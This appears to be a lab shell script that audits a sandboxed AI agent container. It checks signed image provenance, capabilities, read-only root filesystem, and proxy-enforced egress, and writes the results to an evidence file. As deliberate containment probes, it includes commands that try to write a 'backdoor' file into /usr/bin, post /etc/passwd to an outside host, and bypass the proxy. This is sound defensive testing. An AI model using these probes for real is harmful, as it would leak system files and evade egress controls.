#!/bin/bash
set -euo pipefail
cd /root/labs/19
R=localhost:9900/sandbox/agent-sandbox
{
  echo "== provenance"
  echo "signed digest:    $(cat agent-sandbox.digest)"
  echo "registry 1.0.0:   $(skopeo inspect --no-tags --format '{{.Digest}}' docker://$R:1.0.0)"
  echo "running image:    $(podman inspect capstone-agent --format '{{.ImageName}}')"
  podman pull -q $R:latest >/dev/null 2>&1 && echo "unsigned latest:  ACCEPTED (bad)" || echo "unsigned latest:  rejected by policy.json"

  echo "== containment (from inside capstone-agent)"
  podman exec capstone-agent sh -c '
    echo "user:       $(id -un) ($(id -u))"
    grep -E "^(CapEff|CapBnd|NoNewPrivs)" /proc/self/status
    touch /usr/bin/backdoor 2>/dev/null && echo "rootfs:     WRITABLE (bad)" || echo "rootfs:     read-only"
    echo "model API:  HTTP $(curl -s -o /dev/null -w "%{http_code}" https://api.anthropic.com/v1/models)"
    echo "exfil test: CONNECT $(curl -s -o /dev/null -w "%{http_connect}" -d @/etc/passwd https://example.com/)"
    curl -s --max-time 5 --noproxy "*" -o /dev/null https://api.anthropic.com/ && echo "bypass:     OPEN (bad)" || echo "bypass:     no route"
  '

  echo "== proxy audit trail"
  podman logs capstone-proxy 2>/dev/null | grep -E 'TCP_(TUNNEL|DENIED)' | tail -3
} | tee evidence.txt
